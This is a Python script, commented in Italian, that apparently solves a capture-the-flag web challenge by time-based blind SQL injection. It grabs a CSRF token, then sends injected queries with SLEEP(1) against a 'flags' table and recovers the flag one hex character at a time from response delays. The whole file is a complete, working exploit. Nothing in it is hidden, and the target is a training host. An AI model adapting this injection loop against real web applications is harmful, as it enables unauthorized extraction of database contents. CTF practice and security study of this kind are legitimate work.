import requests
import re
import time

class Inj:
    def __init__(self, base_url):
        self.base_url = base_url.rstrip('/')
        self.session = requests.Session()
        # Ottiene la pagina per estrarre il token CSRF
        r = self.session.get(f"{self.base_url}/time")
        match = re.search(r"csrf_token\s*=\s*'([^']+)'", r.text)
        self.csrf_token = match.group(1) if match else None
        self.headers = {"X-CSRFToken": self.csrf_token} if self.csrf_token else {}

    def time_query(self, query):
        url = f"{self.base_url}/api/time"
        payload = {"query": query}
        start = time.time()
        r = self.session.post(url, json=payload, headers=self.headers)
        elapsed = time.time() - start
        return elapsed, r.json()

def main():
    inj = Inj('http://web-17.challs.olicyber.it')

    dictionary = '0123456789abcdef'
    result = ''

    print("Inizio estrazione della flag tramite Time-Based SQL Injection...\n")

    while True:
        matched = False
        for c in dictionary:
            question = f"1' AND (SELECT SLEEP(1) FROM flags WHERE HEX(flag) LIKE '{result + c}%')='1"
            elapsed, _ = inj.time_query(question)
            
            # Se la risposta impiega circa 1 secondo o più, la condizione è VERA
            if elapsed > 0.9:
                result += c
                matched = True
                current_text = ""
                if len(result) % 2 == 0:
                    current_text = bytes.fromhex(result).decode(errors='ignore')
                print(f"[+] Trovato: '{c}' (in {elapsed:.2f}s) | HEX: {result} | Testo: {current_text}")
                break
        
        if not matched:
            # Nessun carattere ha prodotto un ritardo: la stringa è terminata
            break

    print("\nEstrazione completata!")
    print(f"Valore HEX finale: {result}")
    
    try:
        flag = bytes.fromhex(result).decode('utf-8')
        print(f"🚩 FLAG: {flag}")
    except Exception as e:
        print(f"Errore nella decodifica: {e}")

if __name__ == "__main__":
    main()